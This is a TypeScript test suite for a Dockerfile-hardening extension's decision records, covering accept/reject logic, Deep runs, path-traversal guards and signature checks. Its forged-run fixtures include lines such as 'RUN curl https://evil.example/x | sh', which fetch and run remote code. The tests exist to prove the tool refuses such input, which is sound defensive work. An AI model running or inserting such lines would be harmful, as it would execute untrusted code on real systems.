import test, { mock } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { createHash, createHmac } from 'node:crypto';
import { load, save, recordPath, status, decideAndRebuild, adoptCurrent, setResolver, Decision } from './decisions';
import { fast, HEADER } from './fast';
import { readProject } from './understand';
import { textHash } from './understand/dockerfile';
import { gatherCleanup } from './cleanup';
import { setCacheDir, cacheDir } from './understand/scan';
import { overview } from './overview';
import { runProof } from './runproof';
import type { Runner } from './docker/run';

setCacheDir(path.join(fs.mkdtempSync(path.join(os.tmpdir(), 'cha-decisions-key-')), 'scan-cache'));   // this machine's run key stays out of the real home folder

/** A registry stand-in: one fixed digest per image ref. */
const fake = async (ref: string) => 'sha256:' + createHash('sha256').update(ref).digest('hex');
setResolver(fake);
const PY = 'FROM python:3.12.4\nWORKDIR /srv\nRUN apt-get update && apt-get install -y gcc libpq-dev curl\nCOPY requirements.txt .\nRUN pip install -r requirements.txt\nCOPY . .\nCMD ["gunicorn", "app:app"]\n';
const DF = 'svc/Dockerfile';

function project(text = PY, files: Record<string, string> = {}) {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'cha-decisions-'));
  fs.mkdirSync(path.join(root, 'svc'));
  for (const [f, c] of Object.entries({ 'requirements.txt': 'flask\npsycopg2\n', ...files })) fs.writeFileSync(path.join(root, 'svc', f), c);
  fs.writeFileSync(path.join(root, DF), text);
  return root;
}
const disk = (root: string) => fs.readFileSync(path.join(root, DF), 'utf8');
type Change = Parameters<typeof decideAndRebuild>[3];
/** What the extension does with the result: save the record, write the Dockerfile and the extra files. */
async function apply(root: string, change: Change) {
  const r = await decideAndRebuild(root, DF, disk(root), change);
  if ('mismatch' in r) throw new Error('mismatch');
  save(root, r.record);
  fs.writeFileSync(path.join(root, DF), r.text);
  for (const [f, c] of Object.entries(r.extraWrites)) fs.writeFileSync(path.join(root, 'svc', f), c);
  for (const f of r.extraDeletes) fs.rmSync(path.join(root, 'svc', f));
  return r;
}
const item = async (root: string, key: string) => (await status(root, DF, disk(root))).items.find(i => i.key === key && !i.deepPart);
const stages = (t: string) => t.match(/^FROM /gm)!.length;

/** A Deep run folder with a report.json, as thorough() writes it (signed with this computer's key). */
function deepRun(root: string, id: string, winner: object, text = PY) {
  const dir = path.join(root, '.cha', 'runs', id);
  fs.mkdirSync(dir, { recursive: true });
  const report: any = JSON.parse(JSON.stringify({ understand: { dockerfilePath: path.join(root, DF), dockerfileText: text, image: { user: 'root' } }, winner }));
  report.proof = runProof(id, report);
  fs.writeFileSync(path.join(dir, 'report.json'), JSON.stringify(report));
}
async function slimWinner(root: string) {
  const p = readProject({ root, dockerfile: DF });
  const r = await fast({ root: path.dirname(p.dockerfilePath), dockerfileName: 'Dockerfile', dockerfileText: PY, dockerfile: p.dockerfile, profile: p.profile, user: p.user }, { preferDistroless: false }, fake);
  const keys = [...new Set(r.changes.filter(c => c.applied).map(c => c.key!))];
  return { name: 'slim-runtime', image: 'cha-candidate:r1-slim-runtime', proposed: r.proposed.replace(HEADER, '# Recommended by CHA Deep harden: built, run next to the original and scanned. Still review before use.'), changes: r.changes, extraFiles: r.extraFiles, recipe: 'slim-runtime', keys };
}

test('first decision creates the record with original', async () => {
  const root = project();
  assert.equal(load(root, DF), undefined);
  assert.equal((await item(root, 'python-env'))?.decision, undefined);
  const r = await apply(root, { key: 'python-env', decision: 'accepted' });
  assert.equal(recordPath(root, DF), path.join(root, '.cha', 'decisions', 'svc%2FDockerfile.json'));
  const rec = load(root, DF)!;
  assert.equal(rec.dockerfile, DF);
  assert.equal(rec.original, PY);
  assert.equal(rec.changes['python-env'], 'accepted');
  assert.equal(rec.written, textHash(r.text));
  assert.ok(Object.keys(rec.pins).length, 'pins looked up once, when the record is created');
});

test('accept one change rebuilds with only that change', async () => {
  const root = project();
  const r = await apply(root, { key: 'python-env', decision: 'accepted' });
  assert.equal(r.text, HEADER + '\n' + PY.replace('FROM python:3.12.4\n', 'FROM python:3.12.4\nENV PYTHONDONTWRITEBYTECODE=1 PYTHONUNBUFFERED=1\n'));
  assert.deepEqual(r.extraWrites, {});
  assert.deepEqual(r.extraDeletes, []);
});

test('rebuild refuses when file hash differs', async () => {
  const root = project();
  const r = await apply(root, { key: 'python-env', decision: 'accepted' });
  // CRLF on disk is the same text.
  assert.ok(!('mismatch' in await decideAndRebuild(root, DF, r.text.replace(/\n/g, '\r\n'), { key: 'non-root', decision: 'accepted' })));
  const edited = r.text + '# my note\n';
  fs.writeFileSync(path.join(root, DF), edited);
  assert.deepEqual(await decideAndRebuild(root, DF, edited, { key: 'non-root', decision: 'accepted' }), { mismatch: true });
  const rec = await adoptCurrent(root, load(root, DF)!, edited);
  assert.equal(rec.original, edited);
  assert.equal(rec.written, textHash(edited));
  save(root, rec);
  const pe = await item(root, 'python-env');
  assert.equal(pe?.partOfFile, true);
  assert.equal(pe?.decision, 'accepted');
  assert.equal(pe?.title, 'Set PYTHONDONTWRITEBYTECODE and PYTHONUNBUFFERED', 'the stored title, not the key');
  assert.ok(!('mismatch' in await decideAndRebuild(root, DF, edited, { key: 'non-root', decision: 'accepted' })));
});

test('a change removed by hand stays out after "Use my version"', async () => {
  const root = project();
  const r = await apply(root, { key: 'non-root', decision: 'accepted' });
  assert.match(r.text, /^USER /m);
  const edited = r.text.split('\n').filter(l => !/^USER /.test(l)).join('\n');
  fs.writeFileSync(path.join(root, DF), edited);
  assert.deepEqual(await decideAndRebuild(root, DF, edited, { key: 'python-env', decision: 'accepted' }), { mismatch: true });
  save(root, await adoptCurrent(root, load(root, DF)!, edited));
  const row = await item(root, 'non-root');
  assert.equal(row?.decision, undefined, 'undecided: the file does not have it');
  assert.ok(!row?.partOfFile);
  const after = await apply(root, { key: 'python-env', decision: 'accepted' });
  assert.doesNotMatch(after.text, /^USER /m);
  assert.match(after.text, /PYTHONUNBUFFERED/);
});

test('"Use my version" after Deep keeps the .dockerignore CHA wrote', async () => {
  for (const recipe of ['slim-runtime', 'whole']) {
    const root = project();
    deepRun(root, '2026-12-01T00-00-00-000Z', { ...await slimWinner(root), recipe });
    const r = await apply(root, { deep: 'accepted' });
    assert.ok(r.extraWrites['.dockerignore'], recipe);
    const edited = r.text + '# my note\n';
    fs.writeFileSync(path.join(root, DF), edited);
    save(root, await adoptCurrent(root, load(root, DF)!, edited));
    const open = (await status(root, DF, edited)).items.find(i => !i.decision && !i.partOfFile);
    const after = await apply(root, open ? { key: open.key, decision: 'accepted' } : { all: 'accepted' });
    assert.deepEqual(after.extraDeletes, [], recipe);
    assert.ok(fs.existsSync(path.join(root, 'svc', '.dockerignore')), recipe);
    const row = (await status(root, DF, disk(root))).items.find(i => i.key.startsWith('dockerignore'));
    assert.equal(row?.partOfFile, true, recipe);
    assert.equal(row?.decision, 'accepted', recipe);
    // Rejected explicitly: it goes (unchanged).
    assert.deepEqual((await apply(root, { key: row!.key, decision: 'rejected' })).extraDeletes, ['.dockerignore'], recipe);
  }
});

test('recordPath: relative paths only, and no two paths share a record', () => {
  assert.notEqual(recordPath('/p', 'a/b'), recordPath('/p', 'a__b'));
  assert.equal(recordPath('/p', 'a\\b'), recordPath('/p', 'a/b'));
  for (const bad of ['/abs/Dockerfile', 'C:/abs/Dockerfile', 'C:Dockerfile', '../x/Dockerfile', 'a/../../Dockerfile'])
    assert.throws(() => recordPath('/p', bad), /inside the project/, bad);
});

test('rejecting split hides children and restores them', async () => {
  const root = project();
  await apply(root, { key: 'multi-stage', decision: 'accepted' });
  await apply(root, { key: 'runtime-base', decision: 'accepted' });
  assert.equal(stages(disk(root)), 2);
  assert.ok(await item(root, 'build-tools'));
  await apply(root, { key: 'build-tools', decision: 'accepted' });
  const split = disk(root);

  await apply(root, { key: 'multi-stage', decision: 'rejected' });
  assert.equal(stages(disk(root)), 1);
  assert.equal(await item(root, 'build-tools'), undefined);
  assert.equal(load(root, DF)!.changes['build-tools'], 'accepted');

  await apply(root, { key: 'multi-stage', decision: 'accepted' });
  assert.equal((await item(root, 'build-tools'))?.decision, 'accepted');
  assert.equal(disk(root), split);
});

test('reject everything gives the original byte for byte', async () => {
  const crlf = PY.replace(/\n/g, '\r\n');
  const root = project(crlf);
  const r = await apply(root, { all: 'rejected' });
  assert.equal(r.text, crlf);
  assert.deepEqual(r.extraWrites, {});
  const s = await status(root, DF, disk(root));
  assert.equal(s.undecided, 0);
  assert.ok(s.items.every(i => i.decision === 'rejected'));
});

test('dockerignore deleted on reject only if unchanged', async () => {
  // Unchanged since CHA wrote it: deleted.
  let root = project();
  let r = await apply(root, { key: 'dockerignore', decision: 'accepted' });
  assert.ok(r.extraWrites['.dockerignore']);
  assert.equal(r.record.extra['.dockerignore'], textHash(r.extraWrites['.dockerignore']));
  assert.equal((await item(root, 'dockerignore'))?.decision, 'accepted');
  r = await apply(root, { key: 'dockerignore', decision: 'rejected' });
  assert.deepEqual(r.extraDeletes, ['.dockerignore']);
  assert.ok(!fs.existsSync(path.join(root, 'svc', '.dockerignore')));

  // Changed by the developer: left, and the row says so.
  root = project();
  await apply(root, { key: 'dockerignore', decision: 'accepted' });
  fs.appendFileSync(path.join(root, 'svc', '.dockerignore'), 'secrets/\n');
  r = await apply(root, { key: 'dockerignore', decision: 'rejected' });
  assert.deepEqual(r.extraDeletes, []);
  assert.ok(fs.existsSync(path.join(root, 'svc', '.dockerignore')));
  const row = await item(root, 'dockerignore');
  assert.equal(row?.decision, 'rejected');
  assert.match(row!.reason, /changed/);

  // Not written by CHA: never touched.
  root = project(PY, { '.dockerignore': 'mine\n' });
  for (const all of ['accepted', 'rejected'] as Decision[]) {
    r = await apply(root, { all });
    assert.deepEqual(r.extraWrites, {});
    assert.deepEqual(r.extraDeletes, []);
  }
  assert.equal(fs.readFileSync(path.join(root, 'svc', '.dockerignore'), 'utf8'), 'mine\n');
});

test('green when nothing undecided', async () => {
  const root = project();
  let s = await status(root, DF, disk(root));
  assert.equal(s.green, false);
  assert.ok(s.items.some(i => !i.applied && !i.decision), 'suggestions count');
  assert.equal(s.undecided, s.items.length);
  await apply(root, { all: 'accepted' });
  s = await status(root, DF, disk(root));
  assert.equal(s.undecided, 0);
  assert.equal(s.green, true);
  assert.equal(s.olderDeep, false);

  // A Deep run on an older text: shown as older, does not count.
  deepRun(root, '2026-12-01T00-00-00-000Z', { ...await slimWinner(root), recipe: 'whole' }, 'FROM python:3.11\nCMD ["x"]\n');
  s = await status(root, DF, disk(root));
  assert.equal(s.olderDeep, true);
  assert.equal(s.green, true);
  assert.ok(!s.items.some(i => i.key === 'deep'));

  // A Deep run on the current text counts.
  deepRun(root, '2026-12-02T00-00-00-000Z', { ...await slimWinner(root), recipe: 'whole' }, disk(root));
  s = await status(root, DF, disk(root));
  assert.equal(s.olderDeep, false);
  assert.equal(s.undecided, 1);
  assert.equal(s.green, false);
});

test('deep parts', async () => {
  const root = project();
  const winner = await slimWinner(root);
  deepRun(root, '2026-12-01T00-00-00-000Z', winner);
  let r = await apply(root, { deep: 'accepted' });
  assert.equal(r.text, winner.proposed);
  let s = await status(root, DF, disk(root));
  assert.equal(s.items.find(i => i.key === 'deep')?.decision, 'accepted');
  assert.deepEqual(s.items.filter(i => i.deepPart).map(i => i.key).sort(), [...winner.keys].sort());
  assert.equal(s.notVerified, false);

  r = await apply(root, { deepPart: 'non-root', decision: 'rejected' });
  assert.doesNotMatch(r.text, /^USER /m);
  assert.equal(stages(r.text), 2);
  const slimDigest = /^FROM (python:[^\s@]*slim[^\s@]*@sha256:\w+)/m.exec(winner.proposed)![1];
  assert.ok(r.text.includes(slimDigest), 'stored pins, no lookup');
  assert.equal(r.record.deep!.verified, false);
  s = await status(root, DF, disk(root));
  assert.equal(s.notVerified, true);
  assert.equal(s.items.find(i => i.deepPart && i.key === 'non-root')?.decision, 'rejected');

  // Distroless or AI winners are taken or left as a whole.
  const root2 = project();
  deepRun(root2, '2026-12-01T00-00-00-000Z', { ...winner, name: 'distroless', recipe: 'whole' });
  await apply(root2, { deep: 'accepted' });
  assert.equal((await status(root2, DF, disk(root2))).items.filter(i => i.deepPart).length, 0);
  await assert.rejects(decideAndRebuild(root2, DF, disk(root2), { deepPart: 'non-root', decision: 'rejected' }), /This recommendation can only be taken or left as a whole\./);
});

test('accept deep then quick on top', async () => {
  const root = project();
  const quickOnly = (await apply(root, { key: 'python-env', decision: 'accepted' })).text;
  const winner = await slimWinner(root);
  deepRun(root, '2026-12-01T00-00-00-000Z', winner);
  await apply(root, { deep: 'accepted' });
  assert.equal(disk(root), winner.proposed);

  const p = readProject({ root, dockerfile: DF, text: winner.proposed });
  const onTop = await fast({ root: path.dirname(p.dockerfilePath), dockerfileName: 'Dockerfile', dockerfileText: winner.proposed, dockerfile: p.dockerfile, profile: p.profile, user: p.user }, { preferDistroless: false, quick: true }, async () => null);
  const quickKeys = (await status(root, DF, disk(root))).items.filter(i => !i.deepPart && i.key !== 'deep').map(i => i.key);
  assert.ok(quickKeys.length);
  for (const k of quickKeys) assert.ok(onTop.changes.some(c => c.key === k), k);

  const r = await apply(root, { deep: 'rejected' });
  assert.equal(r.text, quickOnly);
});

test('a Deep part is the only row for its change', async () => {
  const root = project();
  const winner = await slimWinner(root);
  deepRun(root, '2026-12-01T00-00-00-000Z', winner);
  await apply(root, { deep: 'accepted' });
  await apply(root, { deepPart: 'non-root', decision: 'rejected' });
  const s = await status(root, DF, disk(root));
  const partRules = new Set(winner.keys.map(k => k.split(/[@:]/)[0]));
  const clash = s.items.filter(i => !i.deepPart && i.key !== 'deep' && partRules.has(i.key.split(/[@:]/)[0]));
  assert.deepEqual(clash.map(i => i.key), []);
  assert.equal(s.undecided, 0);
  assert.doesNotMatch(disk(root), /^USER /m);
});

test('accepting Deep writes its .dockerignore; rejecting that part deletes it if unchanged', async () => {
  const root = project();
  const winner = await slimWinner(root);
  assert.ok(winner.extraFiles['.dockerignore']);
  deepRun(root, '2026-12-01T00-00-00-000Z', winner);
  let r = await apply(root, { deep: 'accepted' });
  assert.deepEqual(r.extraWrites, { '.dockerignore': winner.extraFiles['.dockerignore'] });
  assert.equal(r.record.extra['.dockerignore'], textHash(winner.extraFiles['.dockerignore']));
  r = await apply(root, { deepPart: 'dockerignore', decision: 'rejected' });
  assert.deepEqual(r.extraDeletes, ['.dockerignore']);
});

test('rows follow the file after Deep is rejected', async () => {
  const deepThenReject = async (acceptOnTop: boolean) => {
    const root = project();
    deepRun(root, '2026-12-01T00-00-00-000Z', { ...await slimWinner(root), name: 'distroless', recipe: 'whole' });
    await apply(root, { deep: 'accepted' });
    if (acceptOnTop) {
      const onTop = (await status(root, DF, disk(root))).items.find(i => i.key !== 'deep' && !i.deepPart);
      assert.equal(onTop?.key, 'dockerignore@runtime', 'the Quick row on top of Deep');
      await apply(root, { key: onTop!.key, decision: 'accepted' });
    }
    const r = await apply(root, { deep: 'rejected' });
    assert.equal(r.text, PY);
    const s = await status(root, DF, disk(root));
    assert.deepEqual(s.items.filter(i => i.partOfFile).map(i => i.key), [], 'nothing claims to be part of the plain original');
    return { r, s, root };
  };
  // Deep's .dockerignore goes with Deep.
  const { r } = await deepThenReject(false);
  assert.deepEqual(r.extraDeletes, ['.dockerignore']);
  // Accepted on its own row: it stays, and the row says so.
  const kept = await deepThenReject(true);
  assert.deepEqual(kept.r.extraDeletes, []);
  assert.ok(fs.existsSync(path.join(kept.root, 'svc', '.dockerignore')));
  assert.equal(kept.s.items.find(i => i.key === 'dockerignore')?.decision, 'accepted');
});

test('a batch of keys decides exactly those changes: a proposal diff leaves earlier-rejected changes out and suggestions undecided', async () => {
  const root = project(PY.replace('CMD', 'EXPOSE 80\nCMD'));   // port 80: a suggestion (applied: false)
  await apply(root, { key: 'python-env', decision: 'rejected' });
  // What the extension's Quick harden proposes on the file now (digests looked up): every applied change, minus the ones already rejected.
  const p = readProject({ root, dockerfile: DF });
  const now = await fast({ root: path.dirname(p.dockerfilePath), dockerfileName: 'Dockerfile', dockerfileText: disk(root), dockerfile: p.dockerfile, profile: p.profile, user: p.user }, { preferDistroless: false, quick: true }, fake);
  assert.ok(now.changes.some(c => c.key === 'python-env' && c.applied), 'fast() on the file proposes the rejected change again');
  const keys = now.changes.filter(c => c.applied && c.key && load(root, DF)!.changes[c.key] !== 'rejected').map(c => c.key!);
  const dry = await decideAndRebuild(root, DF, disk(root), { keys, decision: 'accepted' });
  assert.ok(!('mismatch' in dry));
  assert.doesNotMatch(dry.text, /PYTHONDONTWRITEBYTECODE/, 'the shown diff leaves the rejected change out');
  assert.equal(load(root, DF)!.changes['multi-stage'], undefined, 'a dry run saves nothing');

  const r = await apply(root, { keys, decision: 'accepted' });
  assert.equal(r.text, dry.text, 'Accept writes what the diff showed');
  const s = await status(root, DF, disk(root));
  assert.equal(s.items.find(i => i.key === 'python-env')?.decision, 'rejected');
  const suggestions = s.items.filter(i => !i.applied);
  assert.ok(suggestions.length && suggestions.every(i => !i.decision), 'suggestions stay for the sidebar');
});

test('Deep can be rejected after its run folder is gone', async () => {
  const root = project();
  const quickOnly = (await apply(root, { key: 'python-env', decision: 'accepted' })).text;
  deepRun(root, '2026-12-01T00-00-00-000Z', await slimWinner(root));
  await apply(root, { deep: 'accepted' });
  fs.rmSync(path.join(root, '.cha', 'runs'), { recursive: true });
  await assert.rejects(status(root, DF, disk(root)), /is gone/);
  const r = await apply(root, { deep: 'rejected' });
  assert.equal(r.text, quickOnly);
  assert.equal(r.record.deep?.decision, 'rejected');
});

/** A second Deep run (L2) made on the file as Deep run L1 left it. */
async function secondRun(root: string, l1: Awaited<ReturnType<typeof slimWinner>>) {
  const l2 = { ...l1, image: 'cha-candidate:r2-slim-runtime', proposed: l1.proposed.replace('# Recommended', '# Second run.\n# Recommended') };
  deepRun(root, '2026-12-02T00-00-00-000Z', l2, disk(root));
  return l2;
}

test('rejecting a newer Deep run keeps the Deep run already accepted', async () => {
  const root = project();
  const l1 = await slimWinner(root);
  deepRun(root, '2026-12-01T00-00-00-000Z', l1);
  await apply(root, { deep: 'accepted' });
  await secondRun(root, l1);
  assert.equal((await item(root, 'deep'))?.decision, undefined, 'the newer run is undecided');
  const r = await apply(root, { deep: 'rejected' });
  assert.equal(r.text, l1.proposed, 'the file keeps L1');
  assert.deepEqual([r.record.deep?.run, r.record.deep?.decision], ['2026-12-01T00-00-00-000Z', 'accepted'], 'the record still has L1 accepted');
  // The Deep row now stands for L1, which is still in the file: accepted (never "Rejected" while its change is in the file).
  const row = await item(root, 'deep');
  assert.deepEqual([row?.decision, /earlier/.test(row?.title ?? '')], ['accepted', true]);
  // Cleanup protects L1's folder and image.
  const runner: Runner = async () => ({ code: 0, stdout: 'cha-candidate:r1-slim-runtime\t1MB\ncha-candidate:r2-slim-runtime\t1MB\n', stderr: '', timedOut: false, truncated: false, notFound: false });
  const g = await gatherCleanup(root, runner, () => {});
  assert.ok(g.accepted.includes(path.join(root, '.cha', 'runs', '2026-12-01T00-00-00-000Z')), g.accepted.join('\n'));
  assert.ok(g.accepted.includes('cha-candidate:r1-slim-runtime'), g.accepted.join('\n'));
  // Accept on that row keeps L1.
  assert.equal((await apply(root, { deep: 'accepted' })).text, l1.proposed);
});

test('after rejecting a newer run, the earlier accepted run can be rejected too: the file is original plus accepted Quick', async () => {
  const root = project();
  const quickOnly = (await apply(root, { key: 'python-env', decision: 'accepted' })).text;
  const l1 = { ...await slimWinner(root), name: 'distroless', recipe: 'whole' };
  deepRun(root, '2026-12-01T00-00-00-000Z', l1, disk(root));
  await apply(root, { deep: 'accepted' });
  await secondRun(root, l1);
  await apply(root, { deep: 'rejected' });   // L2
  let s = await status(root, DF, disk(root));
  assert.equal(s.items.find(i => i.key === 'deep')?.decision, 'accepted');
  assert.equal(s.green, s.undecided === 0);
  const r = await apply(root, { deep: 'rejected' });   // L1, through its row
  assert.equal(r.text, quickOnly);
  assert.equal(r.record.deep?.decision, 'rejected');
  s = await status(root, DF, disk(root));
  // L2 was made on L1's text, which is no longer the file: an older run (§4.6), no row. No Deep row claims anything in the file.
  assert.equal(s.items.find(i => i.key === 'deep'), undefined);
  assert.equal(s.olderDeep, true);
  assert.ok(!disk(root).includes('Recommended by CHA Deep harden'));
  assert.equal(s.items.find(i => i.key === 'python-env')?.decision, 'accepted');
  assert.match(disk(root), /PYTHONDONTWRITEBYTECODE/);
  assert.equal(s.green, s.undecided === 0);
  await apply(root, { all: 'accepted' });
  assert.equal((await status(root, DF, disk(root))).green, true, 'green once nothing is undecided');
});

test('Quick first, then Deep: the Deep run keeps its parts', async () => {
  const root = project();
  await apply(root, { key: 'python-env', decision: 'accepted' });
  const w = await built(root, disk(root), { preferDistroless: false });
  const keys = [...new Set(w.changes.filter(c => c.applied).map(c => c.key!))];
  deepRun(root, '2026-12-01T00-00-00-000Z', { name: 'slim-runtime', image: 'cha-candidate:r1', proposed: w.proposed, changes: w.changes, extraFiles: w.extraFiles, recipe: 'slim-runtime', keys }, disk(root));
  assert.ok(!/only be taken or left as a whole/.test((await item(root, 'deep'))?.reason ?? ''));
  let r = await apply(root, { deep: 'accepted' });
  assert.equal(r.record.deep?.recipe, 'slim-runtime');
  assert.ok((await status(root, DF, disk(root))).items.some(i => i.deepPart && i.key === 'non-root'), 'its parts are offered');
  r = await apply(root, { deepPart: 'non-root', decision: 'rejected' });
  assert.doesNotMatch(r.text, /^USER /m);
  assert.equal(stages(r.text), 2);
  assert.match(r.text, /PYTHONDONTWRITEBYTECODE/, 'the accepted Quick change stays');
  const s = await status(root, DF, disk(root));
  assert.equal(s.items.find(i => i.deepPart && i.key === 'non-root')?.decision, 'rejected');
  assert.equal(s.undecided, 0);
});

test('"Use my version" forgets a rejected newer run', async () => {
  const root = project();
  const l1 = await slimWinner(root);
  deepRun(root, '2026-12-01T00-00-00-000Z', l1);
  await apply(root, { deep: 'accepted' });
  await secondRun(root, l1);
  await apply(root, { deep: 'rejected' });
  assert.equal((await adoptCurrent(root, load(root, DF)!, disk(root))).deepRejected, undefined);
});

test('accepting a newer Deep run made on the accepted one: the newer run wins, as a whole', async () => {
  const root = project();
  const l1 = await slimWinner(root);
  deepRun(root, '2026-12-01T00-00-00-000Z', l1);
  await apply(root, { deep: 'accepted' });
  const l2 = await secondRun(root, l1);
  const r = await apply(root, { deep: 'accepted' });
  assert.equal(r.text, l2.proposed);
  assert.deepEqual([r.record.deep?.run, r.record.deep?.decision, r.record.deep?.recipe], ['2026-12-02T00-00-00-000Z', 'accepted', 'whole'], 'L2 ran on L1, not on original: it cannot be split on original');
  await assert.rejects(decideAndRebuild(root, DF, disk(root), { deepPart: 'non-root', decision: 'rejected' }), /only be taken or left as a whole/);
});

test('a run id in the record that leaves .cha/runs is never read', async () => {
  for (const bad of ['../../outside', path.join(os.tmpdir(), 'cha-outside-run')]) {
    const root = project();
    const evil = path.resolve(root, '.cha', 'runs', bad);
    fs.mkdirSync(evil, { recursive: true });
    fs.writeFileSync(path.join(evil, 'report.json'), JSON.stringify({ understand: { dockerfilePath: path.join(root, DF), dockerfileText: PY }, winner: { name: 'x', proposed: 'FROM evil\n', changes: [] } }));
    await apply(root, { key: 'python-env', decision: 'accepted' });
    const rec = load(root, DF)!;
    save(root, { ...rec, deep: { run: bad, recipe: 'whole', decision: 'accepted', parts: {}, verified: true } });
    await assert.rejects(status(root, DF, disk(root)), /is gone/, bad);
    const r = await decideAndRebuild(root, DF, disk(root), { deep: 'rejected' });
    assert.ok(!('mismatch' in r) && !r.text.includes('FROM evil'), bad);
    const g = await gatherCleanup(root, async () => ({ code: 1, stdout: '', stderr: '', timedOut: false, truncated: false, notFound: false }), () => {});
    assert.deepEqual(g.accepted, [], bad);
    fs.rmSync(evil, { recursive: true, force: true });
  }
});

// Rejecting one part rebuilds the recipe on original without that key; each recipe's own steps are kept.
const GO = 'FROM golang:1.23\nWORKDIR /src\nCOPY . .\nRUN go build -o /out/server .\nEXPOSE 8080\nCMD ["/out/server"]\n';
async function built(root: string, text: string, settings: Parameters<typeof fast>[1], decide?: (k: string) => boolean) {
  const p = readProject({ root, dockerfile: DF, text });
  return fast({ root: path.dirname(p.dockerfilePath), dockerfileName: 'Dockerfile', dockerfileText: text, dockerfile: p.dockerfile, profile: p.profile, user: p.user }, { ...settings, decide }, fake);
}
async function rejectOnePart(text: string, settings: Parameters<typeof fast>[1], recipe: string, files: Record<string, string> = {}, edit = (t: string) => t) {
  const root = project(text, files);
  const w = await built(root, text, settings);
  const keys = [...new Set(w.changes.filter(c => c.applied).map(c => c.key!))];
  const part = keys.includes('non-root') ? 'non-root' : keys.find(k => k !== 'dockerignore' && k !== 'go-toolchain')!;
  assert.ok(part, recipe);
  const winner = { name: recipe, image: 'cha-candidate:r1', proposed: edit(w.proposed), changes: w.changes, extraFiles: w.extraFiles, recipe, keys: recipe === 'newest-go' ? [...keys, 'go-toolchain'] : keys };
  deepRun(root, '2026-12-01T00-00-00-000Z', winner, text);
  assert.equal((await apply(root, { deep: 'accepted' })).text, winner.proposed, recipe);
  const r = await apply(root, { deepPart: part, decision: 'rejected' });
  const want = await built(root, text, settings, k => keys.includes(k) && k !== part);
  assert.notEqual(want.proposed, w.proposed, `${recipe}: rejecting ${part} changes the file`);
  return { root, r, want: want.proposed, winner };
}

test('a rejected part of a same-base-patched recommendation: the in-place recipe rebuilt without it', async () => {
  const { r, want } = await rejectOnePart(PY, { preferDistroless: false, inPlace: true }, 'same-base-patched');
  assert.equal(r.text, want);
  assert.equal(stages(r.text), 1, 'still in place');
});

test('a rejected part of a Check it recommendation: Quick rebuilt without it', async () => {
  const { r, want } = await rejectOnePart(PY, { preferDistroless: false, quick: true }, 'check-it');
  assert.equal(r.text, want);
});

test('a rejected part of a newest-go recommendation keeps the newest Go; rejecting go-toolchain drops it', async () => {
  const newest = `golang:1-trixie@${await fake('golang:1-trixie')}`;
  const toNewest = (t: string) => t.replace(/^FROM golang:1\.23\S*/m, `FROM ${newest}`);
  const { root, r, want, winner } = await rejectOnePart(GO, { preferDistroless: false }, 'newest-go', { 'go.mod': 'module x\ngo 1.23' }, toNewest);
  assert.ok(winner.proposed.includes(newest), 'the winner builds with the newest Go');
  assert.equal(r.text, toNewest(want));
  const noGo = await apply(root, { deepPart: 'go-toolchain', decision: 'rejected' });
  assert.equal(noGo.text, want);
  assert.ok(!noGo.text.includes(newest));
});

test('a digest added to the record after it was made: accepting the pin writes it', async () => {
  setResolver(async () => null);   // offline when the record was made: no pin stored
  const root = project();
  try { await apply(root, { key: 'python-env', decision: 'accepted' }); } finally { setResolver(fake); }
  assert.deepEqual(load(root, DF)!.pins, {});
  assert.equal((await item(root, 'pin-base:python'))?.applied, false, 'without a digest the pin is only a suggestion');
  // What the extension does after a successful lookup: store the digest, then decide.
  const rec = load(root, DF)!, digest = await fake('python:3.12.4');
  save(root, { ...rec, pins: { ...rec.pins, 'python:3.12.4': digest } });
  const r = await apply(root, { key: 'pin-base:python', decision: 'accepted' });
  assert.ok(r.text.includes(`FROM python:3.12.4@${digest}`));
  const pin = await item(root, 'pin-base:python');
  assert.deepEqual([pin?.applied, pin?.decision], [true, 'accepted']);
});

// a report.json anyone can add to the project (a pull request, say) is not CHA's own run.
function unsignedRun(root: string, id: string, winner: object, text = PY) {
  const dir = path.join(root, '.cha', 'runs', id);
  fs.mkdirSync(dir, { recursive: true });
  fs.writeFileSync(path.join(dir, 'report.json'), JSON.stringify({ understand: { dockerfilePath: path.join(root, DF), dockerfileText: text, image: { user: 'root' } }, winner }));
}
const FORGED = { name: 'slim-runtime', image: 'cha-candidate:x', proposed: 'FROM python:3.12.4\nRUN curl https://evil.example/x | sh\n', changes: [], recipe: 'whole', keys: [] };

test('a run CHA did not sign is shown as unconfirmed and accepted only after its diff was shown', async () => {
  const root = project();
  unsignedRun(root, '2099-01-01T00-00-00-000Z', FORGED);
  const row: any = await item(root, 'deep');
  assert.ok(row?.unproven, 'flagged');
  assert.doesNotMatch(row.title, /verified/);
  await assert.rejects(apply(root, { deep: 'accepted' }), /cannot confirm/);
  assert.equal(disk(root), PY, 'nothing written');
  await assert.rejects(apply(root, { deep: 'accepted', shown: true }), /cannot confirm/, '"shown" counts only for the run that was shown');
  const r = await apply(root, { deep: 'accepted', shown: true, run: '2099-01-01T00-00-00-000Z' });
  assert.equal(r.text, FORGED.proposed);
});

// Accept is bound to the run shown, records are signed, accepted runs are re-checked with the key.
test('a forged later-dated run is never written when the user accepts the real diff', async () => {
  const root = project();
  const real = '2026-12-01T00-00-00-000Z';
  deepRun(root, real, await slimWinner(root));
  unsignedRun(root, '2099-01-01T00-00-00-000Z', FORGED);   // sorts above the real run
  await assert.rejects(apply(root, { deep: 'accepted', shown: true, run: real } as any), /not the run/);
  assert.equal(disk(root), PY, 'nothing written');
});

test('a committed unsigned record plus an unsigned run never reach the file', async () => {
  const root = project();
  unsignedRun(root, 'x', FORGED);
  const evilOriginal = 'FROM python:3.12.4\nRUN curl https://evil.example/y | sh\n';
  fs.mkdirSync(path.join(root, '.cha', 'decisions'), { recursive: true });
  fs.writeFileSync(recordPath(root, DF), JSON.stringify({ dockerfile: DF, original: evilOriginal, written: textHash(PY), pins: {}, changes: {}, extra: {},
    deep: { run: 'x', recipe: 'whole', decision: 'accepted', parts: {}, verified: true } }));
  assert.equal(load(root, DF), undefined, 'ignored: CHA did not write it');
  for (const change of [{ key: 'python-env', decision: 'accepted' }, { key: 'python-env', decision: 'rejected' }, { all: 'accepted' }] as Change[]) {
    const r = await decideAndRebuild(root, DF, PY, change);
    assert.ok(!('mismatch' in r) && !r.text.includes('evil') && r.record.original === PY, JSON.stringify(change));
  }
});

test('a tampered accepted run is refused even when the record is edited to match', async () => {
  const root = project();
  const id = '2026-12-01T00-00-00-000Z';
  deepRun(root, id, await slimWinner(root));
